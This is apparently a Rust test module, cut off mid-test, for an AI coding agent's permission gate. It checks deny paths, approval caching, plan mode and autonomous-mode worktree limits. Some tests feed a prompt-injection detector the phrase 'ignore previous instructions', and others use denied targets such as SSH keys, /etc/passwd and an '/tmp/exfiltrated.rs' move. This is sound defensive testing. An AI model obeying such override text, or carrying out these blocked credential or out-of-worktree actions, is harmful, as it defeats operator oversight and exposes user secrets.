    #[tokio::test]
    async fn deny_paths_blocks_a_move_whose_source_and_destination_both_match() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.ssh")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/.ssh/id_ed25519",
                "/home/user/.ssh/id_ed25519.bak",
            ))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn always_allow_for_a_move_does_not_cover_a_different_destination_with_the_same_source() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let first = gate
            .check(&move_request("/home/user/project/a.rs", "/home/user/project/b.rs"))
            .await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // Same exact pair again: cached, no second prompt.
        let second = gate
            .check(&move_request("/home/user/project/a.rs", "/home/user/project/b.rs"))
            .await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // Same source, different destination: still prompts.
        let third = gate
            .check(&move_request("/home/user/project/a.rs", "/home/user/project/c.rs"))
            .await;
        assert_eq!(third, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    #[tokio::test]
    async fn autonomous_mode_allows_a_move_within_the_worktree() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/project/src/a.rs",
                "/home/user/project/src/b.rs",
            ))
            .await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_denies_a_move_whose_destination_is_outside_the_worktree() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/project/src/a.rs",
                "/tmp/exfiltrated.rs",
            ))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("cwd") || reason.contains("worktree"), "reason: {reason}");
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_denies_a_move_whose_source_is_outside_the_worktree() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/tmp/outside.rs",
                "/home/user/project/src/inside.rs",
            ))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("cwd") || reason.contains("worktree"), "reason: {reason}");
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_denies_a_move_once_injection_taint_is_flagged() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let injection_taint = InjectionTaint::new();
        injection_taint.flag(InjectionFinding {
            source: "read_file: notes.txt".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint);

        let decision = gate
            .check(&move_request(
                "/home/user/project/src/a.rs",
                "/home/user/project/src/b.rs",
            ))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("notes.txt"), "reason: {reason}");
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    fn propose_request() -> PermissionRequest {
        PermissionRequest {
            tool_name: FIELD_NOTES_PROPOSE.to_string(),
            action: ActionKind::Internal,
            target: PermissionTarget::Other("field_notes_propose vm.address".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[tokio::test]
    async fn a_field_note_proposal_is_allowed_unless_an_autonomous_run_is_tainted() {
        let prompter = Arc::new(FakePrompter { response: UserResponse::Deny(None), calls: AtomicUsize::new(0) });
        let autonomous_mode = AutonomousMode::new();
        let injection_taint = InjectionTaint::new();
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode.clone(),
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint.clone());
        // Interactive, and autonomous before any taint: allowed, no prompt.
        assert_eq!(gate.check(&propose_request()).await, PermissionDecision::Allow);
        autonomous_mode.set_active(true);
        assert_eq!(gate.check(&propose_request()).await, PermissionDecision::Allow);
        injection_taint.flag(InjectionFinding {
            source: "read_file: CHANGES.txt".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let PermissionDecision::Deny(Some(reason)) = gate.check(&propose_request()).await else {
            panic!("a tainted autonomous run must not queue proposals");
        };
        assert!(reason.contains("CHANGES.txt"), "{reason}");
        // Interactive use after the taint: still allowed (the operator is there).
        autonomous_mode.set_active(false);
        assert_eq!(gate.check(&propose_request()).await, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn deny_paths_short_circuits_without_prompting() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.ssh")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/.ssh/id_ed25519"))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn deny_paths_blocks_a_generic_write_under_the_config_directory() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.config/aivyx-coder")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request(
                "/home/user/.config/aivyx-coder/config.toml",
            ))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn reads_auto_allow_without_prompting() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&read_request("/home/user/project/src/main.rs"))
            .await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn internal_actions_auto_allow_without_prompting() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "set_tasks".to_string(),
            action: ActionKind::Internal,
            target: PermissionTarget::Other("session task list".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let decision = gate.check(&request).await;
        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn always_allow_caches_per_exact_target_only() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let first = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // Same exact target again: cached, no second prompt.
        let second = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // A different target still prompts.
        let third = gate.check(&write_request("/home/user/project/b.rs")).await;
        assert_eq!(third, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    /// Task 8 (security audit, 2026-09-16): `forget_always_allow` must
    /// actually evict the entry `check` itself cached — proving that
    /// `PermissionKey::from_request` computed on a request built
    /// independently (a fresh literal here, standing in for a request
    /// rebuilt by `aivyx-core`'s compaction path from a historical
    /// `ToolCall`) still hashes and compares equal to the key `check`
    /// inserted for the very same target.
    #[tokio::test]
    async fn forget_always_allow_evicts_a_cached_entry_and_forces_a_fresh_prompt() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let first = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        gate.forget_always_allow(&write_request("/home/user/project/a.rs"));

        // The eviction must actually have taken effect: a repeat of the
        // exact same target must prompt again, not silently reuse the
        // (now supposedly forgotten) cached approval.
        let second = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            2,
            "forget_always_allow must have evicted the cache entry, forcing a second prompt"
        );
    }

    /// The exact-target discipline `always_allow_caches_per_exact_target_only`
    /// already proves for caching must hold for eviction too: forgetting one
    /// target must not disturb a different target's own cached approval.
    #[tokio::test]
    async fn forget_always_allow_does_not_disturb_a_different_cached_target() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        gate.check(&write_request("/home/user/project/a.rs")).await;
        gate.check(&write_request("/home/user/project/b.rs")).await;
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);

        gate.forget_always_allow(&write_request("/home/user/project/a.rs"));

        // a.rs was forgotten -- prompts again.
        gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 3);

        // b.rs was never touched -- still cached, no third-for-b prompt.
        gate.check(&write_request("/home/user/project/b.rs")).await;
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 3);
    }

    /// Task 8 review Finding 2 (security audit, 2026-09-16):
    /// `forget_always_allow` must never remove a key seeded from
    /// `[[permissions.allowed_commands]]` at construction — a
    /// conversation-history record disappearing (what compaction's eviction
    /// call responds to) has no bearing on whether the operator's config
    /// still trusts the command. This matters most in autonomous mode,
    /// which never prompts: before this fix, a compaction pass that dropped
    /// the turn-group recording a pre-approved command's most recent
    /// invocation (including the auto-verification command every `--auto`
    /// run requires) would permanently deny that command for the rest of
    /// the session, with nothing able to re-approve it.
    #[tokio::test]
    async fn forget_always_allow_never_evicts_a_config_pre_approved_command() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![("cargo".to_string(), vec!["test".to_string()])],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let pre_approved = PermissionRequest {
            tool_name: "run_command".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["test".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        // Sanity check: it's pre-approved and autonomous mode never prompts.
        assert_eq!(
            gate.check(&pre_approved).await,
            PermissionDecision::AllowAlways
        );
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);

        // Simulate compaction (or `/clear`) dropping the turn-group that
        // recorded this command's most recent invocation.
        gate.forget_always_allow(&pre_approved);

        // Must still be callable -- autonomous mode has no one to re-prompt,
        // so if this were evicted the command would be permanently denied
        // for the rest of the session.
        assert_eq!(
            gate.check(&pre_approved).await,
            PermissionDecision::AllowAlways,
            "a config-seeded pre-approval must survive forget_always_allow"
        );
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must not have been asked to prompt at any point"
        );
    }

    /// Forgetting a request that was never cached (or already evicted) must
    /// be a harmless no-op, not a panic — compaction may legitimately try
    /// to evict a call whose approval was `Allow` (never cached) rather
    /// than `AllowAlways`, or one already forgotten by an earlier pass.
    #[tokio::test]
    async fn forget_always_allow_on_an_uncached_request_is_a_harmless_noop() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        gate.forget_always_allow(&write_request("/home/user/project/never-cached.rs"));
        // No panic, and the gate still works normally afterward.
        let decision = gate
            .check(&write_request("/home/user/project/never-cached.rs"))
            .await;
        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn write_approval_does_not_satisfy_a_forget_on_the_same_topic() {
        // Regression test for the final-review finding: memory_write and
        // memory_forget both use ActionKind::PersistentMemory with a
        // PermissionTarget::Other built from the same resolved topic. Before
        // the tools tool-qualified their target strings (`"memory_write
        // <topic>"` / `"memory_forget <topic>"`), PermissionKey::from_request
        // keyed an Other target on {action, description} only — so an
        // Always-Allow cached for a memory_write on a topic would silently
        // also satisfy a memory_forget on that same topic, letting an
        // approval meant for "remember this" authorize an unprompted,
        // irreversible delete.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let write_request = PermissionRequest {
            tool_name: "memory_write".to_string(),
            action: ActionKind::PersistentMemory,
            target: PermissionTarget::Other("memory_write global:editor".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let forget_request = PermissionRequest {
            tool_name: "memory_forget".to_string(),
            action: ActionKind::PersistentMemory,
            target: PermissionTarget::Other("memory_forget global:editor".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let write_decision = gate.check(&write_request).await;
        assert_eq!(write_decision, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // The forget on the same topic must still prompt — the write's
        // cache entry must not satisfy it.
        let forget_decision = gate.check(&forget_request).await;
        assert_eq!(forget_decision, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    #[tokio::test]
    async fn interact_actions_never_touch_the_always_allow_cache() {
        // repl_send and repl_stop both use ActionKind::Interact with a
        // PermissionTarget::Other("repl_send session" / "repl_stop
        // session") — until they were tool-qualified, both used the
        // identical "repl session" string, the same collision shape that
        // was a real, live bug for memory_write/memory_forget. Unlike that
        // case, this one was never exploitable: `check`'s Interact arm
        // (crates/aivyx-sandbox/src/confirmation.rs) returns
        // `PermissionDecision::Allow` unconditionally, before the function
        // ever reaches the Always-Allow cache lookup/insert — so an
        // Interact request never even calls the prompter, let alone reads
        // or writes `self.always_allow`. This test proves that directly:
        // the prompter is configured to return `AllowAlways` (which would
        // populate the cache if it were ever consulted), but the call
        // count stays at zero and the decision is plain `Allow`, not
        // `AllowAlways`.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let send_request = PermissionRequest {
            tool_name: "repl_send".to_string(),
            action: ActionKind::Interact,
            target: PermissionTarget::Other("repl_send session".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let stop_request = PermissionRequest {
            tool_name: "repl_stop".to_string(),
            action: ActionKind::Interact,
            target: PermissionTarget::Other("repl_stop session".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let send_decision = gate.check(&send_request).await;
        assert_eq!(send_decision, PermissionDecision::Allow);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "Interact must never reach the prompter, let alone the cache"
        );

        let stop_decision = gate.check(&stop_request).await;
        assert_eq!(stop_decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn deny_paths_wins_over_read_auto_allow() {
        // Locks in the order inside `check`: the deny-list is consulted
        // before the read-auto-allow shortcut, not after. A refactor that
        // swapped the order (e.g. to skip the deny check for reads as an
        // "optimization") would silently start auto-allowing reads of
        // denied paths — and every other test in this file uses either a
        // Write request or a non-denied Read, so none of them would catch
        // that regression.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.ssh")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&read_request("/home/user/.ssh/id_ed25519"))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn always_allow_for_a_command_does_not_cover_a_different_argv_with_the_same_program() {
        // Regression test for audit finding #3: PermissionKey::Command used
        // to key the Always-Allow cache by `program` alone, dropping `args`
        // — approving `cargo test` would have silently also auto-approved
        // `cargo build` or any other argv sharing the same program name.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let test_request = PermissionRequest {
            tool_name: "run_command".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["test".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let build_request = PermissionRequest {
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["build".to_string()],
            },
            ..test_request.clone()
        };

        let first = gate.check(&test_request).await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // Same program, different args: must prompt again, not hit the
        // `cargo test` cache entry.
        let second = gate.check(&build_request).await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);

        // The original exact command is still cached on its own.
        let third = gate.check(&test_request).await;
        assert_eq!(third, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    #[tokio::test]
    async fn pre_approved_commands_skip_the_prompt_entirely() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![("cargo".to_string(), vec!["test".to_string()])],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "run_shell".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["test".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let decision = gate.check(&request).await;
        assert_eq!(decision, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);

        // A different argv sharing the same program is NOT pre-approved —
        // the exact-match scoping applies here too.
        let different_args = PermissionRequest {
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["build".to_string()],
            },
            ..request
        };
        let decision = gate.check(&different_args).await;
        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn plan_mode_denies_mutations_even_when_cached_or_pre_approved() {
        // Locks in the check order: the plan-mode deny sits BEFORE the
        // Always-Allow cache and the pre-approved `allowed_commands` tier.
        // A refactor that consulted the cache first would let any approval
        // granted before plan mode was entered execute during planning —
        // exactly what plan mode promises can't happen.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![("cargo".to_string(), vec!["test".to_string()])],
            plan_mode.clone(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        // Cache a write approval while still in Act mode.
        let cached = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(cached, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        plan_mode.set_active(true);

        // The cached write: denied, no prompt, reason names plan mode.
        let decision = gate.check(&write_request("/home/user/project/a.rs")).await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a plan-mode denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("plan mode"));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // The pre-approved command: also denied, also without prompting.
        let pre_approved = PermissionRequest {
            tool_name: "run_command".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["test".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert!(matches!(
            gate.check(&pre_approved).await,
            PermissionDecision::Deny(_)
        ));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn plan_mode_leaves_reads_and_internal_actions_untouched() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode,
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let read = gate.check(&read_request("/home/user/project/a.rs")).await;
        assert_eq!(read, PermissionDecision::Allow);

        let internal = PermissionRequest {
            tool_name: "set_tasks".to_string(),
            action: ActionKind::Internal,
            target: PermissionTarget::Other("session task list".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert_eq!(gate.check(&internal).await, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn deny_paths_still_win_inside_plan_mode() {
        // Both tiers deny here, but the deny_paths reason must be the one
        // reported — a hard block is stronger information than "wait for
        // plan approval", and this locks the deny_paths check first.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.ssh")],
            vec![],
            plan_mode,
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&write_request("/home/user/.ssh/config")).await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason");
        };
        assert!(reason.contains("deny_paths"));
    }

    #[tokio::test]
    async fn toggling_plan_mode_off_restores_cached_approvals_without_reprompting() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode.clone(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        plan_mode.set_active(true);
        assert!(matches!(
            gate.check(&write_request("/home/user/project/a.rs")).await,
            PermissionDecision::Deny(_)
        ));

        plan_mode.set_active(false);
        let restored = gate.check(&write_request("/home/user/project/a.rs")).await;
        assert_eq!(restored, PermissionDecision::AllowAlways);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            1,
            "cache must survive plan mode"
        );
    }

    #[tokio::test]
    async fn plain_deny_is_never_cached() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        gate.check(&write_request("/home/user/project/a.rs")).await;
        gate.check(&write_request("/home/user/project/a.rs")).await;

        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    #[tokio::test]
    async fn autonomous_mode_allows_edits_inside_cwd() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/src/a.rs"))
            .await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never prompt"
        );
    }

    #[tokio::test]
    async fn autonomous_mode_denies_edits_outside_cwd() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(PathBuf::from("/etc/passwd")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let decision = gate.check(&request).await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("cwd") || reason.contains("worktree"), "reason: {reason}");
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_allows_pre_approved_commands_only() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![("cargo".to_string(), vec!["test".to_string()])],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let approved = PermissionRequest {
            tool_name: "run_command".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["test".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert_eq!(gate.check(&approved).await, PermissionDecision::AllowAlways);

        let not_approved = PermissionRequest {
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["publish".to_string()],
            },
            ..approved
